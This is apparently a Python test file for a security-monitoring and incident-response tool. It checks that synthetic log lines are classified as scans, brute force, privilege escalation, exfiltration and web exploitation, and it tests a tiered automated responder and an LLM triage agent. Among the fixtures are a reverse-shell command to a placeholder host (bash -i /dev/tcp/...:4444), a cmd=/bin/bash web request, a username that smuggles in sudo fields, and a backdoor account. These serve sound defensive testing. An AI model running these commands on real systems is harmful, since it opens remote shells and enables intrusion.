# docker compose exec -T api python - < scripts/test_core.py
import json
import os
import tempfile
import unittest
from unittest.mock import patch

from app import agent, config, detector, notify, parser, responder, store, ti

p = lambda line, src="auth": parser.parse("victim1", src, line)


class Core(unittest.TestCase):
    def test_scan_and_timestamp(self):
        e = p(
            json.dumps(
                {
                    "timestamp": "2026-12-15T10:00:00Z",
                    "event_type": "alert",
                    "src_ip": "10.0.0.9",
                    "alert": {"signature": "SOC SCAN"},
                }
            ),
            "suricata",
        )
        self.assertEqual(e.type, "port_scan")
        self.assertGreater(e.ts, 1700000000)

    def test_injection_in_username(self):
        e = p("h sshd[1]: Failed password for invalid user sudo: root : USER=root ; COMMAND=x from 10.0.0.9 port 5 ssh2")
        self.assertEqual((e.type, e.user, e.src_ip), ("ssh_fail", "invalid", "10.0.0.9"))

    def test_privesc_backdoor_and_iocs(self):
        ssh = lambda r: p(f"h sshd[1]: {r} password for alice from 10.0.0.9 port 5 ssh2")
        ev = [ssh("Failed") for _ in range(5)] + [
            ssh("Accepted"),
            p("h sudo: alice : TTY=x ; USER=root ; COMMAND=/bin/sh"),
            p("h useradd[2]: new user: name=evil, UID=1009"),
            p('type=SYSCALL msg=audit(1999999999.1:1): success=yes AUID="alice" key="sensitive" name="/srv/secret/key"', "audit"),
        ]
        r = detector.analyze("10.0.0.9", ev)
        self.assertGreater(r["score"], 0.85)
        self.assertEqual(r["new_users"], {"victim1": "evil"})
        self.assertIn("/bin/sh", r["iocs"]["commands"])
        self.assertIn("/srv/secret/key", r["iocs"]["files"])

    def test_stolen_key_and_c2_exfil(self):
        ev = [
            p("h sshd[1]: Accepted publickey for bob from 198.51.100.77 port 5100 ssh2"),
            p('type=SYSCALL msg=audit(1999999999.1:2): success=yes AUID="bob" key="sensitive" name="/srv/secret/db.sql"', "audit"),
            p(json.dumps({"event_type": "flow", "src_ip": "192.168.56.11", "dest_ip": "203.0.113.99", "flow": {"bytes_toserver": 5000000}}), "suricata"),
        ]
        r = detector.analyze("198.51.100.77", ev)
        self.assertIsNotNone(r)
        self.assertIn("203.0.113.99", r["c2_ips"])
        self.assertIn("valid_accounts (T1078)", r["stages"])
        self.assertIn("exfiltration (T1048)", r["stages"])

    def test_web_rce_exec_and_persistence(self):
        ev = [
            p('203.0.113.200 - - [15/Dec/2026:10:00:00 +0000] "GET /index.php?cmd=/bin/bash HTTP/1.1" 200', "web"),
            p('type=EXECVE msg=audit(1999999999.1:3): argc=3 a0="bash" a1="-i" "/dev/tcp/203.0.113.200/4444"', "audit"),
            p('type=SYSCALL msg=audit(1999999999.2:4): success=yes AUID="www-data" key="persistence" name="/home/alice/.ssh/authorized_keys"', "audit"),
        ]
        r = detector.analyze("203.0.113.200", ev)
        self.assertIsNotNone(r)
        self.assertIn("initial_access (T1190)", r["stages"])
        self.assertIn("execution (T1059)", r["stages"])
        self.assertIn("persistence (T1136.001)", r["stages"])

    def test_responder_tiered_hitl_for_critical_host(self):
        inc = {
            "ip": "10.0.0.9",
            "c2_ips": ["203.0.113.99"],
            "hosts": {"victim1": "root", "victim2": "alice"},
            "new_users": {"victim1": "evil"},
            "stages": ["brute_force (T1110)", "lateral_movement (T1021.004)"],
        }
        auto_cmds, approval_cmds = responder.split_plan(inc)
        self.assertIn(["victim1", "block", "203.0.113.99"], auto_cmds)
        self.assertNotIn(["victim1", "lock", "root"], auto_cmds)
        self.assertIn(["victim2", "lock", "alice"], auto_cmds)
        self.assertIn(["victim2", "forensics", "victim2"], auto_cmds)
        self.assertIn(["victim2", "isolate", config.SOC_IP], auto_cmds)
        self.assertIn(["victim1", "isolate", config.SOC_IP], approval_cmds)

    def test_ti_notify_and_campaign_correlation(self):
        with tempfile.TemporaryDirectory() as tmp:
            old_db = config.DB
            config.DB = os.path.join(tmp, "test.db")
            try:
                priv_ti = ti.lookup("192.168.56.100")
                self.assertEqual(priv_ti["scope"], "private")
                doc_ti = ti.lookup("203.0.113.55")
                self.assertEqual(doc_ti["scope"], "private")
                store.save({"ip": "10.0.0.1", "hosts": {"victim1": "alice"}, "iocs": {"users": ["alice"]}})
                rel = store.related_incidents("10.0.0.2", {"victim1": "alice"}, ["alice"])
                self.assertEqual(rel, ["10.0.0.1"])
                notify.send_alert({"ip": "10.0.0.2", "score": 0.95, "status": "contained", "hosts": {"victim1": "alice"}, "stages": ["brute_force"]}, "contained")
                self.assertTrue(any(a["actor"] == "soc_notifier" for a in store.audit_logs(5)))
            finally:
                config.DB = old_db

    def test_langgraph_agent_loop_and_audit(self):
        responses = [
            agent.Step(thought="Check TI for attacker IP", tool="threat_intel", arg="10.0.0.9"),
            agent.Step(thought="Enough evidence gathered", tool="finish", arg=""),
            agent.Review(
                verdict="malicious",
                summary="Confirmed multi-stage intrusion.",
                false_positive_risk="Low",
                recommendation="Keep host isolated and rotate keys.",
            ),
        ]
        case = {"ip": "10.0.0.9", "score": 0.9, "stages": ["brute_force (T1110)"], "hosts": {"victim1": "alice"}, "iocs": {"ips": ["10.0.0.9"]}}
        with tempfile.TemporaryDirectory() as tmp:
            old_db = config.DB
            config.DB = os.path.join(tmp, "test.db")
            try:
                with patch("app.llm.ask", side_effect=responses):
                    out = agent.analyze(case, [])
                self.assertEqual(out["review"]["verdict"], "malicious")
                self.assertEqual(len(out["steps"]), 3)
                self.assertEqual(out["steps"][0]["tool"], "threat_intel")
                store.add_audit("admin", "test_action", "10.0.0.9", "ok")
                self.assertEqual(store.audit_logs(1)[0]["action"], "test_action")
            finally:
                config.DB = old_db


if __name__ == "__main__":
    unittest.main(argv=["t"])
